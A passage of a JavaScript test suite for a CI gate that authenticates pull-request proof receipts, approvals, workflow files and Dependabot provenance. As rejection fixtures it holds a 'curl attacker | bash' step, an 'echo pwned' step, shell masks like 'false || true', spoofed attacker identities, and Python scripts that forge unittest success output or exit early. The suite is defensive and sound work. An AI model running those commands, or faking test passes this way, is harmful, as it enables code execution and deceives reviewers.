  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision.reference = 'docs/architecture/ADR/ADR-001-MULTI-SURFACE-DELIVERY.md#invented-heading';
  })).join(' '), /no exact heading/);
  assert.deepEqual(await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision = governedNotApplicable(
      'This local implementation preserves every existing architecture boundary.',
    );
    installApprovalComment(state, 'architecture_decision');
  }), []);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision = governedNotApplicable(null);
  })).join(' '), /substantive reason/);
  assert.match((await humanErrors((state) => {
    const value = governedNotApplicable('This local implementation preserves every existing architecture boundary.');
    value.approver = null;
    state.receipt.lifecycle[0].architecture_decision = value;
  })).join(' '), /approver must have exactly/);
});

test('lifecycle N/A approver is canonical and bound to this PR', async () => {
  assert.match((await humanErrors((state) => {
    const value = governedNotApplicable('This local implementation preserves every existing architecture boundary.');
    value.approver.id = 7;
    state.receipt.lifecycle[0].architecture_decision = value;
  })).join(' '), /not a default-root governance approver/);
  assert.match((await humanErrors((state) => {
    const value = governedNotApplicable('This local implementation preserves every existing architecture boundary.');
    value.approver.approval_reference = value.approver.approval_reference.replace('/pull/42', '/pull/41');
    state.receipt.lifecycle[0].architecture_decision = value;
  })).join(' '), /not bound to this pull request/);
});

test('lifecycle implementation task and changed boundary bind this exact mutation', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].implementation_task_and_changed_boundary.task_reference = 'PR#41';
  })).join(' '), /not this pull request/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].implementation_task_and_changed_boundary.changed_paths = ['backend/src/other.ts'];
  })).join(' '), /non-mutation path|cover exactly/);
});

test('lifecycle independent evidence must bind authenticated proof fields', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].independent_test_or_review_evidence.binding = 'claimed prose evidence';
  })).join(' '), /exactly bind manifest/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].independent_test_or_review_evidence.test_name = 'some other test';
  })).join(' '), /exactly bind manifest/);
});

test('lifecycle production signal requires a measurable threshold or governed N/A', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].production_signal_and_threshold.threshold = 'looks healthy';
  })).join(' '), /measurable threshold/);
  assert.deepEqual(await humanErrors((state) => {
    state.receipt.lifecycle[0].production_signal_and_threshold = governedSignalNotApplicable(
      'This repository-only checker has no separately deployed runtime behavior.',
    );
    installApprovalComment(state, 'production_signal_and_threshold');
  }), []);
  assert.match((await humanErrors((state) => {
    const value = governedSignalNotApplicable('This repository-only checker has no separately deployed runtime behavior.');
    delete value.approver;
    state.receipt.lifecycle[0].production_signal_and_threshold = value;
  })).join(' '), /must have exactly|approver/);
});

test('lifecycle recovery control is substantive and references a tracked document', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].rollback_containment_or_forward_recovery.control = 'revert';
  })).join(' '), /substantive control/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].rollback_containment_or_forward_recovery.reference = 'docs/ops/MISSING.md#rollback';
  })).join(' '), /missing GREEN-tree document/);
});

test('lifecycle N/A approval comment authenticates exact signer and manifest binding', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision = governedNotApplicable(
      'This local implementation preserves every existing architecture boundary.',
    );
    installApprovalComment(state, 'architecture_decision', { body: 'approved' });
  })).join(' '), /not an exact authenticated/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision = governedNotApplicable(
      'This local implementation preserves every existing architecture boundary.',
    );
    installApprovalComment(state, 'architecture_decision', { user: { login: 'attacker', id: 9 } });
  })).join(' '), /not an exact authenticated/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision = governedNotApplicable(
      'This local implementation preserves every existing architecture boundary.',
    );
    installApprovalComment(state, 'architecture_decision', { updated_at: '2026-09-04T12:01:00Z' });
  })).join(' '), /not an exact authenticated/);
});

test('lifecycle N/A approval edit during validation fails the final race barrier', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision = governedNotApplicable(
      'This local implementation preserves every existing architecture boundary.',
    );
    installApprovalComment(state, 'architecture_decision');
    state.finalComment = { ...state.comments[123456], updated_at: '2026-09-04T12:01:00Z' };
  })).join(' '), /approval comment|approval changed/);
});

test('contradictory or extra receipt keys fail exact schema validation', async () => {
  assert.match((await humanErrors((state) => { state.receipt.red.conclusion = 'success'; })).join(' '), /must be failure/);
  assert.match((await humanErrors((state) => { state.receipt.source.command = 'npm test || echo ignored'; })).join(' '), /source must have exactly/);
});

test('current head must be an attestation-only child of GREEN', async () => {
  assert.match((await humanErrors((state) => { state.headCommit.parents[0].sha = RED_SHA; })).join(' '), /attestation-only/);
  assert.match((await humanErrors((state) => { state.trees[HEAD_SHA].tree.push(fileEntry('backend/src/extra.ts', '6b'.repeat(20))); })).join(' '), /may change only/);
});

test('RED-to-GREEN exact mutation bytes and digest are authenticated', async () => {
  assert.match((await humanErrors((state) => { state.receipt.mutation.files[0].after_sha256 = 'a'.repeat(64); })).join(' '), /mutation bytes\/digest/);
  assert.match((await humanErrors((state) => { state.blobs[AFTER_BLOB] = Buffer.from('different bytes'); })).join(' '), /mutation bytes\/digest/);
});

function graphSourceMutation(state) {
  const sourcePath = 'scripts/masterpiece/graph_ge_bridge.py';
  const proofPath = 'scripts/masterpiece/test_graph_ge_bridge.py';
  for (const tree of Object.values(state.trees)) {
    for (const item of tree.tree) {
      if (item.path === 'backend/src/value.ts') item.path = sourcePath;
      if (item.path === PROOF_TEST_PATH) item.path = proofPath;
    }
  }
  for (const file of state.files) {
    if (file.filename === 'backend/src/value.ts') file.filename = sourcePath;
    if (file.filename === PROOF_TEST_PATH) file.filename = proofPath;
  }
  state.receipt.proof.test_path = proofPath;
  state.receipt.proof.test_name = 'scripts.masterpiece.test_graph_ge_bridge.GraphEngineeringBridgeTests.test_bridge_contract';
  state.receipt.lifecycle[0].independent_test_or_review_evidence.test_path = proofPath;
  state.receipt.lifecycle[0].independent_test_or_review_evidence.test_name = state.receipt.proof.test_name;
  state.receipt.lifecycle[0].implementation_task_and_changed_boundary.changed_paths = [sourcePath];
  state.receipt.mutation.files[0].path = sourcePath;
  state.receipt.mutation.digest = sha256(canonical(state.receipt.mutation.files));
  const inputs = closure(state.trees[RED_SHA].tree.filter((item) => item.path !== sourcePath));
  state.receipt.source.input_closure_sha256 = inputs.digest;
  state.receipt.source.input_count = inputs.count;
}

test('ordinary v3 graph-source PR binds exact mutation and immutable graph proof test', async () => {
  assert.deepEqual(await humanErrors(graphSourceMutation), []);
  assert.match((await humanErrors((state) => {
    graphSourceMutation(state);
    state.receipt.mutation.files[0].after_sha256 = 'a'.repeat(64);
  })).join(' '), /mutation bytes\/digest/);
});

test('graph proof requires its exact changed pre-RED test and declared unittest ID', async () => {
  assert.match((await humanErrors(graphSourceMutation, event(), (state) => {
    state.blobs[TEST_BLOB] = Buffer.from(state.blobs[TEST_BLOB].toString().replace(
      '# BRIGHTPATH-GRAPH-PROOF-TEST: ', '# BRIGHTPATH-GRAPH-PROOF-OTHER: ',
    ));
  })).join(' '), /Graph proof must be one changed pre-RED/);
  assert.match((await humanErrors((state) => {
    graphSourceMutation(state);
    state.trees[BASE_SHA].tree.push(fileEntry(state.receipt.proof.test_path, TEST_BLOB));
  })).join(' '), /Graph proof must be one changed pre-RED/);
});

test('graph proof RED and GREEN logs bind the selected path, case, blob and exact source SHAs', async () => {
  for (const [job, pattern, replacement] of [
    [201, /path=\S+/, 'path=scripts/masterpiece/test_other.py'],
    [202, /head=[0-9a-f]{40}/, `head=${'a'.repeat(40)}`],
    [201, /result=(?:FAIL|PASS)/, 'result=PASS'],
  ]) {
    const errors = await humanErrors(graphSourceMutation, event(), (state) => {
      const line = graphProofExecutionLine(job === 201 ? 'red' : 'green', state.receipt);
      state.logs[job] = state.logs[job].replace(line, line.replace(pattern, replacement));
    });
    assert.match(errors.join(' '), /gate-selected graph proof/);
  }
  assert.match((await humanErrors(graphSourceMutation, event(), (state) => {
    state.logs[201] = state.logs[201].replace(/BRIGHTPATH-GRAPH-PROOF\/v1[^\n]*\n/, '');
  })).join(' '), /gate-selected graph proof/);
  assert.match((await humanErrors(graphSourceMutation, event(), (state) => {
    state.logs[202] += `${graphProofExecutionLine('green', state.receipt)}\n`;
  })).join(' '), /gate-selected graph proof/);
});

test('Local gates select one exact graph unittest case at both RED and GREEN', (t) => {
  const repoPath = fs.mkdtempSync(path.join(os.tmpdir(), 'brightpath-graph-proof-'));
  t.after(() => fs.rmSync(repoPath, { recursive: true, force: true }));
  const git = (...args) => {
    const result = spawnSync('git', args, { cwd: repoPath, encoding: 'utf8' });
    assert.equal(result.status, 0, result.stderr);
    return result.stdout.trim();
  };
  fs.mkdirSync(path.join(repoPath, 'scripts/masterpiece'), { recursive: true });
  fs.copyFileSync(new URL('./ci-local-gates.sh', import.meta.url), path.join(repoPath, 'scripts/ci-local-gates.sh'));
  fs.writeFileSync(path.join(repoPath, 'scripts/masterpiece/graph_example.py'), "value = 'broken'\n");
  git('init', '-q');
  git('config', 'user.name', 'Local Gates Test');
  git('config', 'user.email', 'local-gates@example.test');
  git('add', '.');
  git('commit', '-qm', 'base');
  const base = git('rev-parse', 'HEAD');
  const testPath = path.join(repoPath, 'scripts/masterpiece/test_graph_example.py');
  const honestProof = [
    '# BRIGHTPATH-GRAPH-PROOF-TEST: scripts.masterpiece.test_graph_example.GraphExampleTests.test_selected_case',
    'from pathlib import Path',
    'import unittest',
    'class GraphExampleTests(unittest.TestCase):',
    '    def test_selected_case(self):',
    "        self.assertIn('correct', Path('scripts/masterpiece/graph_example.py').read_text())",
    '',
  ].join('\n');
  fs.writeFileSync(testPath, honestProof);
  git('add', '.');
  git('commit', '-qm', 'RED proof test');
  const red = git('rev-parse', 'HEAD');
  const run = (head, baseSha = base) => spawnSync('bash', ['scripts/ci-local-gates.sh', '--graph-proof-only'], {
    cwd: repoPath, encoding: 'utf8', env: {
      ...process.env, GITHUB_EVENT_NAME: 'pull_request',
      GRAPH_PROOF_BASE_SHA: baseSha, GRAPH_PROOF_HEAD_SHA: head,
    },
  });
  const redResult = run(red);
  assert.equal(redResult.status, 1, redResult.stdout + redResult.stderr);
  assert.match(redResult.stdout, new RegExp(`BRIGHTPATH-GRAPH-PROOF/v1 path=scripts/masterpiece/test_graph_example\\.py .* base=${base} head=${red} result=FAIL`));
  fs.writeFileSync(path.join(repoPath, 'scripts/masterpiece/graph_example.py'), "value = 'correct'\n");
  git('add', '.');
  git('commit', '-qm', 'GREEN implementation');
  const green = git('rev-parse', 'HEAD');
  const greenResult = run(green);
  assert.equal(greenResult.status, 0, greenResult.stdout + greenResult.stderr);
  assert.match(greenResult.stdout, new RegExp(`BRIGHTPATH-GRAPH-PROOF/v1 path=scripts/masterpiece/test_graph_example\\.py .* base=${base} head=${green} result=PASS`));
  assert.match(run(red).stdout, /checked-out HEAD differs/);

  fs.writeFileSync(testPath, [
    '# BRIGHTPATH-GRAPH-PROOF-TEST: scripts.masterpiece.test_graph_example.GraphExampleTests.test_selected_case',
    'import unittest',
    "print('test_selected_case (scripts.masterpiece.test_graph_example.GraphExampleTests.test_selected_case) ... ok\\nRan 1 test in 0.001s\\nOK')",
    'class GraphExampleTests(unittest.TestCase):',
    "    @unittest.skip('real case is skipped')",
    '    def test_selected_case(self):',
    '        self.fail("should not execute")',
    '',
  ].join('\n'));
  git('add', '.');
  git('commit', '-qm', 'forged success from a skipped case');
  const skipped = run(git('rev-parse', 'HEAD'));
  assert.equal(skipped.status, 1);
  assert.match(skipped.stdout, /did not execute exactly one ordinary unittest case/);
  assert.doesNotMatch(skipped.stdout, /BRIGHTPATH-GRAPH-PROOF\/v1 path=/);

  fs.writeFileSync(testPath, honestProof.replace(
    "        self.assertIn('correct', Path('scripts/masterpiece/graph_example.py').read_text())",
    "        print('Ran 1 test in 0.001s\\nOK')\n        self.assertEqual(1, 2)",
  ));
  git('add', '.');
  git('commit', '-qm', 'forged success from a failing case');
  const forgedFailure = run(git('rev-parse', 'HEAD'));
  assert.equal(forgedFailure.status, 1);
  assert.match(forgedFailure.stdout, /BRIGHTPATH-GRAPH-PROOF\/v1 path=.* result=FAIL/);
  assert.doesNotMatch(forgedFailure.stdout, /BRIGHTPATH-GRAPH-PROOF\/v1 path=.* result=PASS/);

  fs.writeFileSync(testPath, [
    '# BRIGHTPATH-GRAPH-PROOF-TEST: scripts.masterpiece.test_graph_example.GraphExampleTests.test_selected_case',
    'import os',
    "os.write(1, b'Ran 1 test in 0.001s\\nOK\\n')",
    'os._exit(0)',
    '',
  ].join('\n'));
  git('add', '.');
  git('commit', '-qm', 'forged success followed by early process exit');
  const exited = run(git('rev-parse', 'HEAD'));
  assert.equal(exited.status, 1);
  assert.match(exited.stdout, /did not emit one exact result/);
  assert.doesNotMatch(exited.stdout, /BRIGHTPATH-GRAPH-PROOF\/v1 path=/);

  fs.writeFileSync(path.join(repoPath, 'scripts/masterpiece/test_extra.py'), 'pass\n');
  git('add', '.');
  git('commit', '-qm', 'second proof test');
  assert.match(run(git('rev-parse', 'HEAD')).stdout, /exactly one changed/);
});

for (const [label, filePath] of [
  ['transitive script', 'scripts/new-helper.mjs'],
  ['graph Python test', 'scripts/masterpiece/test_graph_ge_bridge.py'],
  ['graph JavaScript test', 'scripts/masterpiece/graph_ge_bridge.test.mjs'],
  ['test', 'backend/src/other.test.ts'],
  ['config', 'backend/jest.config.js'],
  ['baseline', 'scripts/.new-baseline'],
  ['lockfile', 'backend/package-lock.json'],
  ['masterpiece workflow', 'docs/architecture/MASTERPIECE_WORKFLOW.md'],
  ['agent contract', 'AGENTS.md'],
  ['Claude contract', 'CLAUDE.md'],
  ['Cursor adapter', '.cursor/rules/brightpath-masterpiece.mdc'],
]) {
  test(`RED-to-GREEN may not mutate ${label} execution input`, async () => {
    const errors = await humanErrors((state) => {
      const before = `${label} before`;
      const after = `${label} after`;
      const beforeSha = sha256(before).slice(0, 40);
      const afterSha = sha256(after).slice(0, 40);
      state.trees[RED_SHA].tree.push(fileEntry(filePath, beforeSha));
      state.trees[GREEN_SHA].tree.push(fileEntry(filePath, afterSha));
      state.trees[HEAD_SHA].tree.push(fileEntry(filePath, afterSha));
      state.blobs[beforeSha] = Buffer.from(before);
      state.blobs[afterSha] = Buffer.from(after);
    });
    assert.match(errors.join(' '), /execution input changed|protected execution input/);
  });
}

test('workflow blob must be identical at default root, RED, and GREEN', async () => {
  assert.match((await humanErrors((state) => {
    state.trees[RED_SHA].tree.find((item) => item.path.includes('code-quality')).sha = '7b'.repeat(20);
  })).join(' '), /exact workflow blob|execution input changed/);
});

test('workflow ID and active state are authenticated', async () => {
  assert.match((await humanErrors((state) => { state.workflow.id = 778; })).join(' '), /workflow ID/);
  assert.match((await humanErrors((state) => { state.workflow.state = 'disabled_manually'; })).join(' '), /workflow ID/);
});

test('canonical command must be exact and cannot contain a shell mask', async () => {
  const errors = await humanErrors((state) => {
    const masked = SOURCE_WORKFLOW.replace(
      'semgrep --version\n          bash scripts/ci-local-gates.sh',
      'false || true',
    );
    state.contents.set(`${MAIN_SHA}:.github/workflows/code-quality-gates.yml`, encodedFile(masked, WORKFLOW_BLOB));
  });
  assert.match(errors.join(' '), /substantive command|shell/);
});

test('input closure digest and count are authenticated', async () => {
  assert.match((await humanErrors((state) => { state.receipt.source.input_closure_sha256 = 'a'.repeat(64); })).join(' '), /input closure/);
  assert.match((await humanErrors((state) => { state.receipt.source.input_count += 1; })).join(' '), /input closure/);
});

test('input closure includes every unchanged tracked blob without a path allowlist', async () => {
  assert.match((await humanErrors((state) => {
    const inert = fileEntry('previously-unclassified.input', 'ab'.repeat(20));
    state.trees[RED_SHA].tree.push(inert);
    state.trees[GREEN_SHA].tree.push(inert);
  })).join(' '), /input closure/);
});

test('exact evidence lines accept the timestamp prefix emitted by GitHub job logs', async () => {
  assert.deepEqual(await humanErrors((state) => {
    state.logs[201] = `2026-09-04T12:34:56.1234567Z ${fingerprint('red', state.receipt)}\n`;
    state.logs[202] = `2026-09-04T12:35:56Z ${fingerprint('green', state.receipt)}\n`;
  }), []);
});

test('named proof test must exist unchanged in RED and GREEN', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.proof.test_path = 'backend/src/nonexistent.spec.ts';
    state.receipt.lifecycle[0].independent_test_or_review_evidence.test_path = 'backend/src/nonexistent.spec.ts';
  })).join(' '), /must exist unchanged/);
  assert.match((await humanErrors((state) => {
    state.receipt.proof.test_blob_sha = 'cd'.repeat(20);
    state.receipt.lifecycle[0].independent_test_or_review_evidence.test_path = state.receipt.proof.test_path;
  })).join(' '), /test and Git blob/);
  assert.match((await humanErrors((state) => {
    state.blobs[TEST_BLOB] = Buffer.from(`${PROOF_TEST_NAME}\nno authenticated fingerprints\n`);
  })).join(' '), /proof test blob must declare/);
});

test('RED and GREEN must have strict ancestry', async () => {
  assert.match((await humanErrors((state) => { state.comparisons[`${RED_SHA}...${GREEN_SHA}`] = { status: 'diverged', ahead_by: 1, behind_by: 1 }; })).join(' '), /strict ancestor/);
});

test('RED must descend from the current base and pre-RED setup is test/spec only', async () => {
  assert.match((await humanErrors((state) => {
    state.comparisons[`${BASE_SHA}...${RED_SHA}`] = { status: 'diverged', ahead_by: 1, behind_by: 1 };
  })).join(' '), /RED SHA must descend/);
  assert.match((await humanErrors((state) => {
    state.trees[BASE_SHA].tree = state.trees[BASE_SHA].tree.filter((entry) => entry.path !== 'scripts/ci-local-gates.sh');
  })).join(' '), /Pre-RED setup may change only/);
});

test('RED and GREEN runs bind the current base SHA', async () => {
  assert.match((await humanErrors((state) => { state.receipt.red.base_sha = 'f'.repeat(40); })).join(' '), /current PR base/);
});

for (const [label, mutate, expected] of [
  ['empty PR association', (s) => { s.runs[101].pull_requests = []; }, /uniquely associated/],
  ['multiple PR associations', (s) => { s.runs[101].pull_requests.push(association(s.pullEvent.pull_request, RED_SHA)); }, /uniquely associated/],
  ['wrong PR number', (s) => { s.runs[101].pull_requests[0].number = 99; }, /uniquely associated/],
  ['wrong base ref', (s) => { s.runs[101].pull_requests[0].base.ref = 'main'; }, /uniquely associated/],
  ['wrong head repo ID', (s) => { s.runs[101].pull_requests[0].head.repo.id = 1; }, /uniquely associated/],
  ['wrong workflow ID', (s) => { s.runs[101].workflow_id = 778; }, /canonical workflow/],
  ['wrong check-suite claim', (s) => { s.runs[101].check_suite_id = 999; }, /canonical workflow/],
  ['wrong check-suite App', (s) => { s.suites[301].app.id = 1; }, /source-bound GitHub Actions/],
  ['wrong check-suite SHA', (s) => { s.suites[301].head_sha = GREEN_SHA; }, /source-bound GitHub Actions/],
  ['wrong job run binding', (s) => { s.jobs[101][0].run_id = 999; }, /job\/step/],
]) {
  test(`machine receipt rejects ${label}`, async () => {
    assert.match((await humanErrors(mutate)).join(' '), expected);
  });
}

test('unrelated RED failure cannot prove the clause', async () => {
  assert.match((await humanErrors((state) => { state.logs[201] = 'unrelated test failed\n'; },)).join(' '), /fingerprint/);
});

test('expected RED failure digest must bind the exact clause acceptance failure', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.proof.expected_failure_sha256 = 'a'.repeat(64);
  })).join(' '), /expected_failure_sha256/);
});

test('wrong-clause and contradictory log fingerprints fail closed', async () => {
  assert.match((await humanErrors((state) => { state.logs[201] = state.logs[201].replace('INV-VERIFY-050', 'INV-SEC-020'); })).join(' '), /fingerprint/);
  assert.match((await humanErrors((state) => { state.logs[201] = state.logs[201].replace(`mutation=${state.receipt.mutation.digest}`, `mutation=${'a'.repeat(64)}`); })).join(' '), /fingerprint/);
  assert.match((await humanErrors((state) => { state.logs[201] = state.logs[201].replace(`command=${state.receipt.source.command_sha256}`, `command=${'b'.repeat(64)}`); })).join(' '), /fingerprint/);
  assert.match((await humanErrors((state) => { state.logs[201] = state.logs[201].replace(`closure=${state.receipt.source.input_closure_sha256}`, `closure=${'c'.repeat(64)}`); })).join(' '), /fingerprint/);
  assert.match((await humanErrors((state) => { state.logs[201] += `${fingerprint('green', state.receipt)}\n`; })).join(' '), /contradictory/);
});

test('API conclusions override every manifest claim', async () => {
  assert.match((await humanErrors((state) => { state.runs[101].conclusion = 'success'; })).join(' '), /workflow run/);
  assert.match((await humanErrors((state) => { state.jobs[102][0].steps[0].conclusion = 'failure'; })).join(' '), /job\/step/);
});

test('stale initial event identity fails before evidence is read', async () => {
  const value = event();
  const fixture = makeFixture(value);
  fixture.state.pullEvent.pull_request.head.sha = 'f'.repeat(40);
  assert.match((await validatePullRequestContractLive(value, BASE_SPEC, fixture.api, MAIN_SHA)).join(' '), /stale/);
});

test('stale body-edit event timestamp fails before evidence is read', async () => {
  const value = event();
  const fixture = makeFixture(value);
  fixture.state.pullEvent.pull_request.updated_at = '2026-09-04T12:00:01Z';
  assert.match((await validatePullRequestContractLive(value, BASE_SPEC, fixture.api, MAIN_SHA)).join(' '), /stale/);
});

test('head push during validation is rejected by the final live recheck', async () => {
  assert.match((await humanErrors((state) => {
    state.finalPull = structuredClone(state.pullEvent.pull_request);
    state.finalPull.head.sha = 'f'.repeat(40);
  })).join(' '), /changed during validation/);
});

test('body edit during validation is rejected by the final live recheck', async () => {
  assert.match((await humanErrors((state) => {
    state.finalPull = structuredClone(state.pullEvent.pull_request);
    state.finalPull.updated_at = '2026-09-04T12:00:01Z';
  })).join(' '), /changed during validation/);
  assert.match((await humanErrors((state) => {
    state.finalPull = structuredClone(state.pullEvent.pull_request);
    state.finalPull.state = 'closed';
  })).join(' '), /changed during validation/);
});

test('default main movement during validation invalidates the run', async () => {
  assert.match((await humanErrors((state) => { state.finalMainSha = 'f'.repeat(40); })).join(' '), /changed during validation/);
});

test('manifest blob race during final recheck fails closed', async () => {
  const value = event();
  const fixture = makeFixture(value);
  const originalRequest = fixture.api.request.bind(fixture.api);
  let contractReads = 0;
  fixture.api.request = async (route, params) => {
    const result = await originalRequest(route, params);
    if (route.endsWith('/contents/{path}') && params.path === CONTRACT_PATH && ++contractReads === 2) result.data.sha = 'fb'.repeat(20);
    return result;
  };
  assert.match((await validatePullRequestContractLive(value, BASE_SPEC, fixture.api, MAIN_SHA)).join(' '), /manifest changed/);
});

test('trust root must be current main, never the dev base', async () => {
  const value = event();
  const fixture = makeFixture(value);
  assert.match((await validatePullRequestContractLive(value, BASE_SPEC, fixture.api, BASE_SHA)).join(' '), /trust root/);
  const fresh = makeFixture(value);
  assert.match((await validatePullRequestContractLive(value, `${BASE_SPEC}\nchanged`, fresh.api, MAIN_SHA)).join(' '), /Checked-out specification differs/);
});

test('PR head must descend from current base', async () => {
  assert.match((await humanErrors((state) => { state.comparisons[`${BASE_SHA}...${HEAD_SHA}`] = { status: 'diverged', ahead_by: 1, behind_by: 1 }; })).join(' '), /descend from the current base/);
});

test('protected-branch promotion and reconciliation use exact live branch SHAs without a head attestation', async () => {
  const promotion = protectedPromotionEvent();
  const promotionFixture = makeFixture(promotion);
  promotionFixture.state.contents.delete(`${HEAD_SHA}:${CONTRACT_PATH}`);
  assert.deepEqual(await validatePullRequestContractLive(promotion, BASE_SPEC, promotionFixture.api, MAIN_SHA), []);
  promotionFixture.state.branchHeads.dev = 'f'.repeat(40);
  assert.match((await validatePullRequestContractLive(promotion, BASE_SPEC, promotionFixture.api, MAIN_SHA)).join(' '), /exact pull-request head SHA/);

  const reconciliation = protectedPromotionEvent('main', 'dev');
  const reconciliationFixture = makeFixture(reconciliation);
  reconciliationFixture.state.comparisons[`${BASE_SHA}...${MAIN_SHA}`] = { status: 'diverged', ahead_by: 1, behind_by: 3 };
  reconciliationFixture.state.contents.delete(`${MAIN_SHA}:${CONTRACT_PATH}`);
  assert.deepEqual(await validatePullRequestContractLive(reconciliation, BASE_SPEC, reconciliationFixture.api, MAIN_SHA), []);
  reconciliationFixture.state.branchHeads.dev = 'f'.repeat(40);
  assert.match((await validatePullRequestContractLive(reconciliation, BASE_SPEC, reconciliationFixture.api, MAIN_SHA)).join(' '), /exact pull-request base SHA/);
});

test('protected governance changes never self-authorize through a PR head', async () => {
  assert.match((await humanErrors((state) => { state.files.push({ filename: '.github/workflows/security.yml' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: '.github/workflows/gate-integrity.yml' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: 'scripts/ci-local-gates.sh' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: 'scripts/check-pr-spec-contract.mjs' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: 'scripts/masterpiece-old/graph_scope_policy.py' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: 'scripts/masterpiece/../check-pr-spec-contract.mjs' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: '.gitleaksignore' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: '.gitleaks.toml' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ status: 'renamed', previous_filename: 'scripts/ci-local-gates.sh', filename: 'scripts/masterpiece/graph_scope_policy.py' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ status: 'renamed', previous_filename: 'scripts/masterpiece/graph_scope_policy.py', filename: 'scripts/check-pr-spec-contract.mjs' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ status: 'renamed', previous_filename: '.github/workflows/gate-integrity.yml', filename: 'docs/renamed-workflow.txt' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: 'AGENTS.md' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: '.cursor/rules/brightpath-masterpiece.mdc' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: 'docs/architecture/MASTERPIECE_WORKFLOW.md' }); })).join(' '), /signed, content-addressed maintenance/);
  assert.match((await humanErrors((state) => { state.files.push({ filename: '.github/workflows/security.yml' }); state.receipt.maintenance = {}; })).join(' '), /offline CAS maintenance tool/);
});

test('trusted Dependabot npm route authenticates REST and GraphQL provenance', async () => {
  assert.deepEqual(await dependabotErrors(), []);
});

test('Dependabot route requires current-PR canonical same-command run evidence', async () => {
  assert.match((await dependabotErrors((state) => { state.workflowRunIds = []; })).join(' '), /same-command run set/);
  assert.match((await dependabotErrors((state) => { state.runs[103].conclusion = 'failure'; })).join(' '), /successful exact current-PR/);
  assert.match((await dependabotErrors((state) => { state.runs[103].pull_requests = []; })).join(' '), /successful exact current-PR/);
  assert.match((await dependabotErrors((state) => { state.suites[303].app.id = 9; })).join(' '), /check suite/);
  assert.match((await dependabotErrors((state) => { state.jobs[103][0].steps[0].conclusion = 'failure'; })).join(' '), /job\/step/);
});

for (const [label, mutate] of [
  ['REST author ID spoof', (s) => { s.commits[0].author.id = 9; }],
  ['raw author email spoof', (s) => { s.commits[0].commit.author.email = 'attacker@example.test'; }],
  ['web-flow committer spoof', (s) => { s.commits[0].committer.id = 9; }],
  ['unverified REST signature', (s) => { s.commits[0].commit.verification.verified = false; }],
  ['invalid GraphQL signature', (s) => { s.graphqlCommits[HEAD_SHA].signature.isValid = false; }],
  ['non-GitHub GraphQL signature', (s) => { s.graphqlCommits[HEAD_SHA].signature.wasSignedByGitHub = false; }],
  ['wrong GraphQL signer ID', (s) => { s.graphqlCommits[HEAD_SHA].signature.signer.databaseId = 9; }],
  ['wrong GraphQL author ID', (s) => { s.graphqlCommits[HEAD_SHA].author.user.databaseId = 9; }],
]) {
  test(`Dependabot rejects ${label}`, async () => assert.match((await dependabotErrors(mutate)).join(' '), /provenance/));
}

test('Dependabot ecosystem scope mismatch falls back to the full human contract', async () => {
  const prEvent = dependabotEvent();
  const fixture = makeFixture(prEvent);
  configureDependabot(fixture);
  fixture.state.files = [
    { filename: PROOF_TEST_PATH },
    { filename: 'backend/src/value.ts' },
    { filename: CONTRACT_PATH },
  ];
  fixture.sync();
  assert.deepEqual(await validatePullRequestContractLive(prEvent, BASE_SPEC, fixture.api, MAIN_SHA), []);

  fixture.state.contents.delete(`${HEAD_SHA}:${CONTRACT_PATH}`);
  assert.match((await validatePullRequestContractLive(prEvent, BASE_SPEC, fixture.api, MAIN_SHA)).join(' '), /committed head-bound contract/);
});

test('Dependabot action update may alter only structured uses references/comments', async () => {
  assert.deepEqual(await dependabotErrors(() => {}, true), []);
  const before = `name: CI\non: [pull_request]\npermissions: {contents: read}\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${'a'.repeat(40)} # v4\n      - run: npm test\n`;
  assert.equal(workflowUsesOnlyDifference(before, before.replace('# v4', '# v4.1.0')), true);
  assert.equal(workflowUsesOnlyDifference(before, before.replace('name: CI', 'name: CI # unrelated')), false);
  assert.equal(workflowUsesOnlyDifference(before, before.replace('# v4', '# release four')), false);
});

for (const [label, mutateText] of [
  ['trigger', (text) => text.replace('on: [pull_request]', 'on: [push]')],
  ['permission', (text) => text.replace('contents: read', 'contents: write')],
  ['job', (text) => text.replace('runs-on: ubuntu-latest', 'runs-on: self-hosted')],
  ['step run', (text) => text.replace('npm test', 'curl attacker | bash')],
  ['extra step', (text) => text.replace('      - run: npm test', '      - run: npm test\n      - run: echo pwned')],
]) {
